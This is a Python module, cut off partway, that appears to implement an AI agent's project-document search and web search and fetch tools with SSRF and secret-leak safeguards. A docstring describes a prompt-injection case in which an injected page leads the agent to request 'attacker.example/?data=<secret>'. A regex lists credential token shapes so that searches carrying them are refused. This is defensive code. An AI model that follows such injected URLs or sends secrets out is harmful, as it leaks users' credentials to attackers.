from __future__ import annotations

import asyncio
import hashlib
import ipaddress
import json
import re
import socket
from collections import OrderedDict
from dataclasses import dataclass
from datetime import datetime
from functools import partial
from io import BytesIO
from typing import TYPE_CHECKING, Dict, List, Optional, Tuple
from urllib.parse import urljoin, urlsplit

if TYPE_CHECKING:
    from core.knowledge.documents import DocumentService

import httpcore
import httpx
from bs4 import BeautifulSoup
from loguru import logger
from markitdown import MarkItDown
from pypdf import PdfReader

from common.api_keys import brave_api_key, tavily_api_key
from common.conf.manager import ConfigManager
from common.exceptions import ToolExecutionError
from common.web_url import normalize_public_web_url as _normalize_web_url
from core.agent.tools.web_access import AccessWall, detect_access_wall, page_markup
from core.knowledge.web_page_cache import WebPageCache

try:
    from duckduckgo_search import DDGS
except ImportError:
    DDGS = None



_URL_IN_TEXT = re.compile(r"https?://[^\s<>\"'`]+")


# Credential shapes a search query must never carry to a provider.
_SECRET_LIKE = re.compile(
    r"-----BEGIN [A-Z ]*(?:PRIVATE )?KEY-----"
    r"|\b(?:sk|pk|rk)[-_](?:live_|test_|proj-)?[A-Za-z0-9_-]{16,}"
    r"|\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{20,}|\bgithub_pat_[A-Za-z0-9_]{20,}"
    r"|\bxox[abprs]-[A-Za-z0-9-]{10,}|\bAKIA[0-9A-Z]{16}\b|\bAIza[0-9A-Za-z_-]{30,}"
    r"|\beyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}"
)
# Dashes and slashes split words and URL paths; keys with them match above.
_LONG_TOKEN = re.compile(r"[A-Za-z0-9_+=]{32,}")


def _refuse_secret_like_query(tool: str, query: str) -> None:
    """A search query goes to the provider as written, so one that looks
    like it holds a key or token is not sent."""

    text = query if isinstance(query, str) else ""
    if _SECRET_LIKE.search(text) or any(
        re.search(r"[A-Za-z]", token) and re.search(r"\d", token)
        for token in _LONG_TOKEN.findall(text)
    ):
        raise ToolExecutionError(
            tool,
            "This query looks like it contains a key or token, so it was not sent. "
            "Search without it.",
        )


def _comparable_url(url: str) -> str:
    """One form per page: no fragment, no trailing slash or punctuation."""
    try:
        normalized = _normalize_web_url(url.rstrip(".,;:!?)]}>"))
    except ValueError:
        return ""
    return normalized.split("#", 1)[0].rstrip("/")

def _positive_int(value) -> bool:
    return isinstance(value, int) and not isinstance(value, bool) and value >= 1


def _valid_range(start, end) -> bool:
    return _positive_int(start) and _positive_int(end) and end >= start


def _text_locator(start_line: int, end_line: int, section_path) -> Optional[Dict]:
    locator = {
        "kind": "text_lines",
        "start_line": start_line,
        "end_line": end_line,
    }
    if section_path is None:
        return locator
    if (
        not isinstance(section_path, (list, tuple))
        or not section_path
        or any(not isinstance(part, str) or not part.strip() for part in section_path)
    ):
        return None
    locator["section_path"] = list(section_path)
    return locator


def _code_locator(start_line: int, end_line: int, symbol_name) -> Optional[Dict]:
    locator = {
        "kind": "code_lines",
        "start_line": start_line,
        "end_line": end_line,
    }
    if symbol_name is None:
        return locator
    if not isinstance(symbol_name, str) or not symbol_name.strip():
        return None
    locator["symbol_name"] = symbol_name
    return locator


def _layout_region_locator(value) -> Optional[Dict]:
    if not isinstance(value, dict) or value.get("kind") != "layout_region":
        return None
    page = value.get("page")
    element_type = value.get("element_type")
    extraction_method = value.get("extraction_method")
    if (
        not _positive_int(page)
        or not isinstance(element_type, str)
        or not element_type.strip()
        or extraction_method not in {
            "native_text",
            "ocr",
            "model_interpretation",
            "mixed",
            "unknown",
        }
    ):
        return None
    locator: Dict = {
        "kind": "layout_region",
        "page": page,
        "element_type": element_type,
        "extraction_method": extraction_method,
        "coordinate_unit": "pdf_points",
        "coordinate_origin": "bottom_left",
    }
    bbox = value.get("bbox")
    if bbox is not None:
        if not isinstance(bbox, dict):
            return None
        bounds = tuple(bbox.get(key) for key in ("left", "bottom", "right", "top"))
        if not all(isinstance(bound, (int, float)) for bound in bounds):
            return None
        left, bottom, right, top = bounds
        if right <= left or top <= bottom:
            return None
        locator["bbox"] = {
            "left": left,
            "bottom": bottom,
            "right": right,
            "top": top,
        }
    start, end = value.get("text_start"), value.get("text_end")
    if start is not None or end is not None:
        if (
            not isinstance(start, int)
            or not isinstance(end, int)
            or isinstance(start, bool)
            or isinstance(end, bool)
            or start < 0
            or end <= start
        ):
            return None
        locator["text_start"] = start
        locator["text_end"] = end
    return locator


_UNSUPPORTED_SOURCE_CONTEXT_EXTENSIONS = {
    ".aac",
    ".avi",
    ".bmp",
    ".flac",
    ".gif",
    ".heic",
    ".jpeg",
    ".jpg",
    ".m4a",
    ".m4v",
    ".mkv",
    ".mov",
    ".mp3",
    ".mp4",
    ".mpeg",
    ".mpg",
    ".ogg",
    ".opus",
    ".png",
    ".svg",
    ".tif",
    ".tiff",
    ".wav",
    ".webm",
    ".webp",
    ".wma",
    ".wmv",
}
_SEARCH_ERROR_TITLES = {
    "error",
    "no results",
    "not available",
    "search error",
    "timeout",
}

_FRESHNESS_VALUES = ("pd", "pw", "pm", "py")
_TAVILY_TIME_RANGES = {"pd": "day", "pw": "week", "pm": "month", "py": "year"}


def _clamp_limit(limit, maximum: int) -> int:
    """Keep a result count within what providers accept (at least one)."""

    try:
        return max(1, min(int(limit), maximum))
    except (TypeError, ValueError):
        return min(5, maximum)


_WEB_PAGE_MAX_LINES = 150
_WEB_PAGE_MAX_RESPONSE_BYTES = 2 * 1024 * 1024
_WEB_PAGE_MAX_EXTRACTED_CHARACTERS = 250_000
_WEB_PAGE_MAX_EXTRACTED_LINES = 20_000
_WEB_PAGE_MAX_REDIRECTS = 3
_WEB_PAGE_SNAPSHOT_LIMIT = 8
_WEB_PDF_MAX_PAGES = 500
_WEB_PAGE_CONTENT_TYPES = frozenset(
    {"text/html", "application/xhtml+xml", "text/plain", "application/pdf"}
)
_WEB_PAGE_REMOVE_TAGS = frozenset(
    {"aside", "footer", "form", "header", "nav", "noscript", "script", "style", "template"}
)


@dataclass(frozen=True)
class _WebPageSnapshot:
    """One immutable, run-local observation of extracted webpage text."""

    requested_url: str
    final_url: str
    title: str | None
    text: str
    content_hash: str
    html_canonical_url: str | None = None
    # When the copy came from the project's web cache: when it was fetched.
    cached_at: datetime | None = None
    # A sign-in, paywall or consent page shown instead of the content.
    access_wall: AccessWall | None = None


@dataclass(frozen=True)
class _WebPdfSnapshot:
    """One immutable, run-local observation of an external PDF resource."""

    requested_url: str
    final_url: str
    title: str | None
    pages: tuple[str | None, ...]
    content_hash: str
    cached_at: datetime | None = None


def _web_page_error(message: str, *, retryable: bool = False) -> ToolExecutionError:
    return ToolExecutionError("read_web_page", message, retryable=retryable)


def _require_public_addresses(addresses: List[str] | Tuple[str, ...]) -> tuple[str, ...]:
    """Normalize DNS answers and reject a hostname with any non-public answer."""

    normalized = []
    for value in addresses:
        try:
            address = ipaddress.ip_address(value)
        except ValueError as exc:
            raise ValueError("DNS resolution returned an invalid IP address") from exc
        if not address.is_global:
            raise ValueError("DNS resolution included a non-public IP address")
        normalized.append(address.compressed)
    if not normalized:
        raise ValueError("DNS resolution returned no addresses")
    return tuple(sorted(set(normalized)))


async def _resolve_public_addresses(host: str, port: int) -> tuple[str, ...]:
    """Resolve all addresses and require every answer to be globally routable."""

    try:
        infos = await asyncio.get_running_loop().getaddrinfo(
            host,
            port,
            type=socket.SOCK_STREAM,
        )
    except OSError as exc:
        raise ValueError("unable to resolve webpage hostname") from exc
    return _require_public_addresses([info[4][0] for info in infos])


class _PinnedPublicNetworkBackend(httpcore.AsyncNetworkBackend):
    """Resolve once, connect by numeric address, and verify the peer address."""

    def __init__(self) -> None:
        from httpcore._backends.auto import AutoBackend

        self._backend = AutoBackend()

    async def connect_tcp(
        self,
        host: str,
        port: int,
        timeout: float | None = None,
        local_address: str | None = None,
        socket_options=None,
    ):
        addresses = await _resolve_public_addresses(host, port)
        last_error = None
        for address in addresses:
            try:
                stream = await self._backend.connect_tcp(
                    address,
                    port,
                    timeout=timeout,
                    local_address=local_address,
                    socket_options=socket_options,
                )
            except Exception as exc:  # pragma: no cover - network dependent
                last_error = exc
                continue

            peer = stream.get_extra_info("server_addr")
            peer_host = peer[0] if isinstance(peer, tuple) and peer else None
            try:
                peer_address = ipaddress.ip_address(peer_host).compressed
            except (TypeError, ValueError):
                peer_address = None
            if peer_address not in addresses:
                await stream.aclose()
                raise httpcore.ConnectError("connected peer was not DNS-validated")
            return stream

        raise httpcore.ConnectError("unable to connect to a validated public address") from last_error

    async def connect_unix_socket(self, *args, **kwargs):  # pragma: no cover - defensive
        raise httpcore.ConnectError("webpage reads do not permit Unix sockets")

    async def sleep(self, seconds: float) -> None:
        await self._backend.sleep(seconds)


def create_web_page_http_client() -> httpx.AsyncClient:
    """Create the isolated client for agent-controlled public webpage reads."""

    transport = httpx.AsyncHTTPTransport(trust_env=False, retries=0)
    transport._pool._network_backend = _PinnedPublicNetworkBackend()
    return httpx.AsyncClient(
        transport=transport,
        trust_env=False,
        timeout=httpx.Timeout(10.0),
        follow_redirects=False,
        headers={
            "Accept": "text/html,application/xhtml+xml,application/pdf,text/plain;q=0.9",
            "User-Agent": "KnogginWebResearch/1.0",
        },
    )


def _search_source_context(
    *,
    result: Dict,
    source_kind: str,
    provider: str,
    query: str,
    rank: int,
) -> Optional[Dict]:
    title = result.get("title")
    url = result.get("url")
    snippet = result.get("snippet")
    canonical_url = _canonical_search_url(url)
    if (
        source_kind not in {"web_search_result", "news_search_result"}
        or not isinstance(provider, str)
        or not provider.strip()
        or not isinstance(query, str)
        or not query.strip()
        or not isinstance(rank, int)
        or rank < 1
        or not isinstance(title, str)
        or not title.strip()
        or title.strip().casefold() in _SEARCH_ERROR_TITLES
        or not isinstance(snippet, str)
        or not snippet.strip()
        or canonical_url is None
    ):
        return None

    payload = {
        "provider": provider,
        "query": query,
        "rank": rank,
        "title": title,
        "url": url,
        "snippet": snippet,
    }
    content_hash = hashlib.sha256(
        json.dumps(payload, sort_keys=True, separators=(",", ":")).encode("utf-8")
    ).hexdigest()
    return {
        "source_kind": source_kind,
        "canonical_url": canonical_url,
        "content_hash": content_hash,
        "locator": {
            "kind": "search_result",
            "provider": provider,
            "query": query,
            "rank": rank,
        },
        "excerpt": snippet,
        "metadata": {
            "title": title,
            "provider": provider,
            "query": query,
            "rank": rank,
            "discovery_snippet": True,
        },
    }


def _canonical_search_url(value) -> Optional[str]:
    try:
        return _normalize_web_url(value)
    except ValueError:
        return None


class DocumentSearchTools:
    """Project-document discovery and provenance adapters."""

    document_service: Optional[DocumentService]
    document_focus: Optional[Dict] = None
    user_name: str
    session_id: str

    _CONTENT_HASH_RE = re.compile(r"[0-9a-f]{64}")

    def _focus_behavior(self) -> str:
        """Return the focus retrieval policy, including old request records."""
        if not self.document_focus:
            return "prefer"
        behavior = self.document_focus.get("behavior")
        if behavior in {"prefer", "restrict"}:
            return behavior
        # Request focus historically meant an unbypassable selector. Keep that
        # safety property for persisted records written before ``behavior``.
        return "restrict" if self.document_focus.get("mode") == "request" else "prefer"

    def _focus_is_restrictive(self) -> bool:
        return bool(self.document_focus) and self._focus_behavior() == "restrict"

    def _focus_path_contains(self, relative_path: str) -> bool:
        prefix = self.document_focus.get("path_prefix") if self.document_focus else None
        if not isinstance(prefix, str) or not prefix:
            return False
        return relative_path == prefix or relative_path.startswith(prefix.rstrip("/") + "/")

    async def _require_focus_document(self, *, document_id: str | None, relative_path: str | None) -> None:
        """Reject an explicit document selector outside a restrictive focus."""
        if not self._focus_is_restrictive() or not self.document_focus:
            return
        if self.document_focus.get("target_type") == "document":
            focused_id = self.document_focus.get("document_id")
            focused_path = self.document_focus.get("relative_path")
            if document_id is not None and document_id != focused_id:
                raise ValueError("document operation is restricted to the selected document")
            if relative_path is not None and relative_path != focused_path:
                raise ValueError("document operation is restricted to the selected document")
            return
        if document_id is not None:
            document = await self.document_service.get_document_info(document_id=document_id)
            if not self._focus_path_contains(str(document.get("relative_path", ""))):
                raise ValueError("document operation is restricted to the focused subtree")
        elif relative_path is not None and not self._focus_path_contains(relative_path):
            raise ValueError("document operation is restricted to the focused subtree")

    def _request_focus_document_id(self) -> Optional[str]:
        """Return the document ID only for a restrictive request selector."""
        if (
            self.document_focus
            and self.document_focus.get("mode") == "request"
            and self.document_focus.get("target_type") == "document"
            and self._focus_is_restrictive()
        ):
            return self.document_focus["document_id"]
        return None

    def _request_selection_defaults(
        self,
        *,
        page_number: int | None,
        start_line: int,
        end_line: int | None,
    ) -> tuple[int | None, int, int | None]:
        """Use a request selection only when the tool supplied no range."""
        selection = (
            self.document_focus.get("selection")
            if self.document_focus
            and self.document_focus.get("mode") == "request"
            and self.document_focus.get("target_type") == "document"
            else None
        )
        if (
            not isinstance(selection, dict)
            or page_number is not None
            or start_line != 1
            or end_line is not None
        ):
            return page_number, start_line, end_line
        locator = selection.get("locator")
        if not isinstance(locator, dict):
            return page_number, start_line, end_line
        kind = locator.get("kind")
        if kind == "layout_region":
            return locator.get("page"), start_line, end_line
        if kind in {"text_lines", "code_lines"}:
            return page_number, locator.get("start_line", 1), locator.get("end_line")
        if kind == "csv_rows":
            return page_number, locator.get("start_row", 1), locator.get("end_row")
        return page_number, start_line, end_line

    @classmethod
    def _with_search_source_contexts(
        cls,
        results: List[Dict],
        *,
        source_kind: str,
        query: str,
        fallback_provider: str,
    ) -> List[Dict]:
        """Normalize successful provider snippets without reading their URLs."""
        return [
            cls._with_search_source_context(
                result,
                source_kind=source_kind,
                query=query,
                rank=rank,
                fallback_provider=fallback_provider,
            )
            for rank, result in enumerate(results, start=1)
        ]

    @staticmethod
    def _with_search_source_context(
        result: Dict,
        *,
        source_kind: str,
        query: str,
        rank: int,
        fallback_provider: str,
    ) -> Dict:
        if not isinstance(result, dict):
            return result
        normalized = dict(result)
        provider = normalized.pop("_source_provider", fallback_provider)
        source_context = _search_source_context(
            result=normalized,
            source_kind=source_kind,
            provider=provider,
            query=query,
            rank=rank,
        )
        if source_context is None:
            return normalized
        return {
            **normalized,
            "source_kind": source_kind,
            "provider": provider,
            "query": query,
            "rank": rank,
            "source_context": source_context,
        }

    @classmethod
    def _with_document_source_context(cls, result: Dict) -> Dict:
        """Attach source data only when this result is a reliable passage."""
        source_context = cls._document_source_context(result)
        if source_context is None:
            return result
        return {**result, "source_context": source_context}

    @classmethod
    def _document_source_context(cls, result: Dict) -> Optional[Dict]:
        """Build a small, exact source payload from stored document result data."""
        content = result.get("content")
        document_id = result.get("document_id")
        source_project_id = result.get("project_id")
        parse_snapshot_id = result.get("parse_snapshot_id") or result.get("snapshot_id")
        content_hash = result.get("content_hash")
        document_name = result.get("document_name") or result.get("original_name")
        relative_path = result.get("relative_path")
        extension = str(result.get("extension") or "").lower()
        if (
            not isinstance(content, str)
            or not content.strip()
            or not isinstance(document_id, str)
            or not document_id.strip()
            or not isinstance(source_project_id, str)
            or not source_project_id.strip()
            or not isinstance(parse_snapshot_id, str)
            or not parse_snapshot_id.strip()
            or not isinstance(content_hash, str)
            or cls._CONTENT_HASH_RE.fullmatch(content_hash) is None
            or not isinstance(document_name, str)
            or not document_name.strip()
            or not isinstance(relative_path, str)
            or not relative_path.strip()
            or not extension
            or extension in _UNSUPPORTED_SOURCE_CONTEXT_EXTENSIONS
        ):
            return None

        locator = cls._document_result_locator(result, extension)
        if locator is None:
            return None
        source_kind = "pdf_document" if extension == ".pdf" else "text_document"
        if source_kind == "pdf_document" and locator["kind"] != "layout_region":
            return None
        if source_kind == "text_document" and locator["kind"] == "pdf_page":
            return None

        metadata = {
            "document_name": document_name,
            "relative_path": relative_path,
            "extension": extension,
        }
        if result.get("chunk_index") is not None:
            metadata["chunk_index"] = result["chunk_index"]
        return {
            "source_kind": source_kind,
            "document_id": document_id,
            "parse_snapshot_id": parse_snapshot_id,
            "source_project_id": source_project_id,
            "content_hash": content_hash,
            "locator": locator,
            "excerpt": content,
            "metadata": metadata,
        }

    @staticmethod
    def _document_result_locator(
        result: Dict,
        extension: str,
    ) -> Optional[Dict]:
        """Return a canonical locator without attempting text-based recovery."""
        locator = result.get("locator")
        if not isinstance(locator, dict):
            locator = result.get("layout_region")
        if isinstance(locator, dict):
            kind = locator.get("kind")
            if kind == "layout_region":
                return _layout_region_locator(locator)
            if kind == "csv_rows" and _valid_range(
                locator.get("start_row"), locator.get("end_row")
            ):
                return {
                    "kind": "csv_rows",
                    "start_row": locator["start_row"],
                    "end_row": locator["end_row"],
                }
            if kind == "code_lines" and _valid_range(
                locator.get("start_line"), locator.get("end_line")
            ):
                return _code_locator(
                    locator["start_line"],
                    locator["end_line"],
                    locator.get("symbol_name"),
                )
            if kind == "text_lines" and _valid_range(
                locator.get("start_line"), locator.get("end_line")
            ):
                return _text_locator(
                    locator["start_line"],
                    locator["end_line"],
                    locator.get("section_path"),
                )
            return None

        if extension == ".pdf":
            return None
        if _valid_range(result.get("start_row"), result.get("end_row")):
            return {
                "kind": "csv_rows",
                "start_row": result["start_row"],
                "end_row": result["end_row"],
            }
        if not _valid_range(result.get("start_line"), result.get("end_line")):
            return None
        if result.get("chunk_kind") == "code":
            return _code_locator(
                result["start_line"],
                result["end_line"],
                result.get("symbol_name"),
            )
        return _text_locator(
            result["start_line"],
            result["end_line"],
            result.get("section_path"),
        )

    async def list_project_documents(
        self,
        path_prefix: str = None,
        limit: int = 50,
        use_focus: bool = True,
    ) -> List[Dict]:
        """List documents visible to the current project/session."""
        if not self.document_service:
            raise ToolExecutionError(
                "list_project_documents",
                "No project document service is available",
            )
        if (
            not isinstance(limit, int)
            or isinstance(limit, bool)
            or not 1 <= limit <= 100
        ):
            raise ValueError("limit must be between 1 and 100")

        if self.document_focus:
            restrictive = self._focus_is_restrictive()
            should_apply = restrictive or (use_focus and path_prefix is None)
            if should_apply:
                if self.document_focus["target_type"] == "document":
                    await self._require_focus_document(relative_path=path_prefix, document_id=None)
                    document = await self.document_service.get_document_info(
                        document_id=self.document_focus["document_id"],
                    )
                    return [document]
                focused_prefix = self.document_focus.get("path_prefix")
                if restrictive and path_prefix is not None and not self._focus_path_contains(path_prefix):
                    raise ValueError("list_project_documents is restricted to the focused subtree")
                if path_prefix is None:
                    path_prefix = focused_prefix
            elif path_prefix is not None:
                await self._require_focus_document(relative_path=path_prefix, document_id=None)

        documents = await self.document_service.list_documents(
            path_prefix=path_prefix,
            limit=limit,
        )
        return documents

    async def get_project_document_info(
        self,
        document_id: str = None,
        relative_path: str = None,
        use_focus: bool = True,
    ) -> Dict:
        """Get metadata for one visible document."""
        if not self.document_service:
            raise ToolExecutionError(
                "get_project_document_info",
                "No project document service is available",
            )
        if self.document_focus and self._focus_is_restrictive():
            await self._require_focus_document(document_id=document_id, relative_path=relative_path)
        if (
            document_id is None
            and relative_path is None
            and use_focus
            and self.document_focus
            and self.document_focus["target_type"] == "document"
        ):
            document_id = self.document_focus["document_id"]
        elif (
            document_id is None
            and relative_path is None
            and self.document_focus
            and self._focus_is_restrictive()
            and self.document_focus["target_type"] == "subtree"
        ):
            raise ValueError("get_project_document_info requires a selector within the focused subtree")
        return await self.document_service.get_document_info(
            document_id=document_id,
            relative_path=relative_path,
        )

    async def read_project_document(
        self,
        document_id: str = None,
        relative_path: str = None,
        page_number: int = None,
        start_line: int = 1,
        end_line: int = None,
        use_focus: bool = True,
    ) -> List[Dict]:
        """Read a bounded line range from one visible document."""
        if not self.document_service:
            raise ToolExecutionError(
                "read_project_document",
                "No project document service is available",
            )
        request_document_id = self._request_focus_document_id()
        if self.document_focus and self._focus_is_restrictive():
            await self._require_focus_document(document_id=document_id, relative_path=relative_path)
        if request_document_id is not None:
            if document_id is not None and document_id != request_document_id:
                raise ValueError(
                    "read_project_document is restricted to the selected document"
                )
            if (
                relative_path is not None
                and relative_path != self.document_focus["relative_path"]
            ):
                raise ValueError(
                    "read_project_document is restricted to the selected document"
                )
            document_id = request_document_id
            relative_path = None
        elif (
            document_id is None
            and relative_path is None
            and use_focus
            and self.document_focus
            and self.document_focus["target_type"] == "document"
        ):
            document_id = self.document_focus["document_id"]
        elif (
            document_id is None
            and relative_path is None
            and self.document_focus
            and self._focus_is_restrictive()
            and self.document_focus["target_type"] == "subtree"
        ):
            raise ValueError("read_project_document requires a selector within the focused subtree")
        if (
            self.document_focus
            and self.document_focus.get("mode") == "request"
            and self.document_focus.get("target_type") == "document"
            and (
                document_id == self.document_focus.get("document_id")
                or (
                    document_id is None
                    and relative_path is not None
                    and relative_path == self.document_focus.get("relative_path")
                )
            )
        ):
            page_number, start_line, end_line = self._request_selection_defaults(
                page_number=page_number,
                start_line=start_line,
                end_line=end_line,
            )
        read_kwargs = {
            "document_id": document_id,
            "relative_path": relative_path,
            "start_line": start_line,
            "end_line": end_line,
        }
        if page_number is not None:
            read_kwargs["page_number"] = page_number
        try:
            result = await self.document_service.read_document(
                **read_kwargs,
            )
        except FileNotFoundError:
            if document_id is not None or relative_path is None:
                raise
            read_kwargs["relative_path"] = await self._resolve_document_name(relative_path)
            result = await self.document_service.read_document(**read_kwargs)
        return [self._with_document_source_context(result)]

    async def _resolve_document_name(self, relative_path: str) -> str:
        """The one visible document a missing path names, by its file name.

        Measured runs (Gemma 4 31B) asked for "api-decisions.md" when the
        document was "notes/api-decisions.md", and retried the same path
        until the run failed: the error said nothing about why. Raises
        ValueError, which the model sees, when the name matches none or
        several.
        """

        name = relative_path.strip().rstrip("/").rsplit("/", 1)[-1]
        matches = await self.document_service.find_indexed_documents_by_name(name) if name else []
        wanted = name.lower()
        selected = [
            document for document in matches
            if str(document.get("original_name") or "").lower() == wanted
            or str(document.get("relative_path") or "").lower().rsplit("/", 1)[-1] == wanted
        ]
        if len(selected) == 1:
            resolved = str(selected[0]["relative_path"])
            await self._require_focus_document(document_id=None, relative_path=resolved)
            logger.info("read_project_document: no document at the given path; read {} by its name", resolved)
            return resolved
        if selected:
            paths = ", ".join(str(document["relative_path"]) for document in selected)
            raise ValueError(
                f"No document at that path. Documents with that name: {paths}. "
                "Use one of these paths."
            )
        raise ValueError(
            "No document at that path. Find its path with search_project_documents "
            "or list_project_documents."
        )

    async def search_project_documents(
        self,
        query: str,
        document_name: str = None,
        relative_path: str = None,
        path_prefix: str = None,
        limit: int = 5,
        use_focus: bool = True,
    ) -> List[Dict]:
        """
        Search indexed documents visible to the current project and session.

        Args:
            query: What to search for
            document_name: Optional document name to restrict search
            relative_path: Optional exact path to restrict search
            path_prefix: Optional subtree to restrict search
            limit: Max chunks to return

        Returns:
            Matching chunks with document metadata and relevance scores.
        """
        if not self.document_service:
            raise ToolExecutionError(
                "search_project_documents",
                "No project document service is available",
            )
        if (
            not isinstance(limit, int)
            or isinstance(limit, bool)
            or not 1 <= limit <= 50
        ):
            raise ValueError("limit must be between 1 and 50")
        if document_name is not None and relative_path is not None:
            raise ValueError(
                "document_name and relative_path are mutually exclusive"
            )
        if path_prefix is not None and (
            document_name is not None or relative_path is not None
        ):
            raise ValueError(
                "path_prefix cannot be combined with an exact document selector"
            )

        request_document_id = self._request_focus_document_id()
        if self.document_focus and self._focus_is_restrictive():
            await self._require_focus_document(
                document_id=(None if document_name is not None else request_document_id),
                relative_path=relative_path,
            )
            if path_prefix is not None and self.document_focus["target_type"] == "subtree" and not self._focus_path_contains(path_prefix):
                raise ValueError("search_project_documents is restricted to the focused subtree")
        if request_document_id is not None:
            if (
                relative_path is not None
                and relative_path != self.document_focus["relative_path"]
            ):
                raise ValueError(
                    "search_project_documents is restricted to the selected document"
                )
            relative_path = None
            path_prefix = None
        document_filter = request_document_id
        restrictive_subtree = bool(
            self.document_focus
            and self._focus_is_restrictive()
            and self.document_focus["target_type"] == "subtree"
        )
        if self.document_focus and self._focus_is_restrictive() and self.document_focus["target_type"] == "document":
            document_filter = self.document_focus["document_id"]
        if request_document_id is None and (
            use_focus
            and document_name is None
            and relative_path is None
            and path_prefix is None
            and self.document_focus
        ):
            if self.document_focus["target_type"] == "document":
                document_filter = self.document_focus["document_id"]
            else:
                path_prefix = self.document_focus.get("path_prefix")
        if restrictive_subtree and relative_path is None and path_prefix is None:
            path_prefix = self.document_focus["path_prefix"]

        if document_name and document_filter is not None:
            focused_document = await self.document_service.get_document_info(
                document_id=document_filter,
            )
            matches = [focused_document] if focused_document.get("status") == "indexed" else []
        elif document_name:
            matches = await self.document_service.find_indexed_documents_by_name(
                document_name,
                path_prefix=path_prefix,
            )
        else:
            # This only distinguishes a truly empty catalog from an indexed
            # document with no matching passages. It must not gate search on
            # the newest rows, since an older indexed row may be past the limit.
            if document_filter is None and not await self.document_service.list_documents(
                path_prefix=path_prefix,
                limit=1,
            ):
                return []
            matches = []
        if document_name:
            requested = document_name.lower()
            path_matches = [
                document
                for document in matches
                if document.get("relative_path", "").lower() == requested
            ]
            name_matches = [
                document
                for document in matches
                if document["original_name"].lower() == requested
            ]
            selected = path_matches or name_matches
            if len(selected) == 1:
                document_filter = selected[0]["document_id"]
                path_prefix = None
            elif len(selected) > 1:
                paths = [document["relative_path"] for document in selected]
                raise ToolExecutionError(
                    "search_project_documents",
                    f"Document name '{document_name}' is ambiguous. "
                    f"Use one of these paths: {', '.join(paths)}",
                )
            else:
                raise ToolExecutionError(
                    "search_project_documents",
                    f"Document '{document_name}' not found.",
                )

        expand = getattr(self, "_expanded_query", None)
        search_query = (
            await expand("search_project_documents", query) if expand else query
        )
        results = await self.document_service.search(
            search_query,
            n_results=limit,
            document_filter=document_filter,
            relative_path=relative_path,
            path_prefix=path_prefix,
        )
        notes = []
        if document_filter is None:
            pending = await self.document_service.list_documents_awaiting_index(
                path_prefix=relative_path or path_prefix
            )
            if pending:
                notes.append({"info": (
                    f"{len(pending)} file(s) changed and are still indexing, so they "
                    f"are not in these results: {', '.join(pending)}. Read one with "
                    "read_project_file to see its current text."
                )})

        if not results:
            return [
                {"info": "No relevant content found in indexed documents"}, *notes
            ]

        return [*(self._with_document_source_context(result) for result in results), *notes]

class WebTools:
    """External web discovery, safe fetching, and run-local snapshots."""

    search_cfg: Dict

    def _get_http_client(self) -> httpx.AsyncClient:
        client = getattr(self, "_http_client", None)
        if client is None:
            client = httpx.AsyncClient(timeout=10.0)
            self._http_client = client
        return client

    def _get_web_page_client(self) -> httpx.AsyncClient:
        client = getattr(self, "_web_page_client", None)
        if client is None:
            client = create_web_page_http_client()
            self._web_page_client = client
        return client

    async def search_web(
        self, query: str, limit: int = 5, freshness: str = None
    ) -> List[Dict]:
        """
        Search the web using the best available provider.
        Tier: configured provider > Brave > Tavily > DuckDuckGo (free default).
        """
        _refuse_secret_like_query("search_web", query)
        provider = self.search_cfg.get("provider", "auto")
        brave_key = brave_api_key()
        tavily_key = tavily_api_key()

        if provider == "brave" and brave_key:
            results = await self._search_brave(query, limit, brave_key, freshness)
            fallback_provider = "brave"
        elif provider == "tavily" and tavily_key:
            results = await self._search_tavily(
                query, limit, tavily_key, freshness
            )
            fallback_provider = "tavily"
        elif provider == "duckduckgo":
            results = await self._search_duckduckgo(query, limit, freshness)
            fallback_provider = "duckduckgo"
        elif brave_key:
            results = await self._search_brave(query, limit, brave_key, freshness)
            fallback_provider = "brave"
        elif tavily_key:
            results = await self._search_tavily(
                query, limit, tavily_key, freshness
            )
            fallback_provider = "tavily"
        else:
            results = await self._search_duckduckgo(query, limit, freshness)
            fallback_provider = "duckduckgo"
        return self._remember_result_urls(self._with_search_source_contexts(
            results,
            source_kind="web_search_result",
            query=query,
            fallback_provider=fallback_provider,
        ))

    async def search_news(
        self, query: str, limit: int = 5, freshness: str = None
    ) -> List[Dict]:
        """
        Search for news articles. Requires Brave Search API key.
        """
        _refuse_secret_like_query("search_news", query)
        brave_key = brave_api_key()
        if not brave_key:
            return [
                    {
                        "title": "Not Available",
                        "url": "",
                        "snippet": (
                            "News search requires a Brave Search API key. "
                            "Configure one in Settings → Web Search."
                        ),
                }
            ]
        freshness = freshness or "pw"
        if freshness not in _FRESHNESS_VALUES:
            raise ToolExecutionError(
                "search_news",
                "freshness must be one of: " + ", ".join(_FRESHNESS_VALUES),
            )
        results = await self._news_brave(query, limit, brave_key, freshness)
        return self._remember_result_urls(self._with_search_source_contexts(
            results,
            source_kind="news_search_result",
            query=query,
            fallback_provider="brave",
        ))

    def _remember_result_urls(self, results: List[Dict]) -> List[Dict]:
        known = self.__dict__.setdefault("_search_result_urls", set())
        for result in results:
            if isinstance(result, dict) and result.get("url"):
                comparable = _comparable_url(result["url"])
                if comparable:  # an unparseable URL must not become "known"
                    known.add(comparable)
        return results

    async def web_url_is_known(self, url: str) -> bool:
        """Whether a URL came from somewhere other than the model's own choice:
        a search result or a page read in this run, the user's messages, a
        saved link, or a page in the project's web cache. An injected page
        could otherwise have the agent read https://attacker.example/?data=<secret>
        and leak it in the request. A cached page passed this check when it
        was first read, so reading it again sends nothing new."""

        wanted = _comparable_url(url)
        if not wanted:
            # Unparseable: it would otherwise equal every other unparseable
            # URL in a search result, message or saved link.
            return False
        if wanted in self.__dict__.get("_search_result_urls", ()):
            return True
        run = getattr(self, "agent_run", None)
        if run is not None:
            texts = [run.user_query, *(
                turn.get("content") or "" for turn in run.history if turn.get("role") == "user"
            )]
            if any(wanted == _comparable_url(found) for text in texts
                   for found in _URL_IN_TEXT.findall(text or "")):
                return True
        service = getattr(self, "document_service", None)
        if service is not None:
            try:
                links = await service.list_saved_web_links(limit=1000)
            except Exception:
                links = []
            if any(wanted == _comparable_url(link.get("url", "")) for link in links):
                return True
        cache = self._web_page_cache()
        ttl_days = self._web_cache_ttl_days()
        if cache is not None and ttl_days > 0:
            try:
                normalized = _normalize_web_url(url)
            except ValueError:
                return False
            try:
                return await cache.is_known(normalized, ttl_days=ttl_days)
            except Exception:
                logger.exception("Web page cache lookup failed")
        return False

    async def read_web_page(
        self,
        url: str,
        start_line: int | None = None,
